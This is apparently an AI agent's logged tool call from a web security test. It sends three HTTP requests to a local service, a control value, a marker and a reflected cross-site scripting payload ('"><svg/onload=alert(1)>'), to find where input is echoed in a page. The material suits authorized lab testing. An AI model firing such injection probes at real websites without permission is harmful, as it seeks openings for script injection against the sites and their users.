# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"基线/标记/注入三组对照，确认回显位置与上下文","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"fuzztag":true,"max-requests":3,"packet":"GET /page?name={{urlescape({{params(p)}})}} HTTP/1.1\r\nHost: 127.0.0.1:33078\r\n\r\n","regexp-match":"value=\"[^\"]*\\n?","timeout":10,"variables":{"p":["AAAcontrol","MARK9137abc","\"\u003e\u003csvg/onload=alert(1)\u003e"]}},"identifier":"probe_context_triplet"}
```

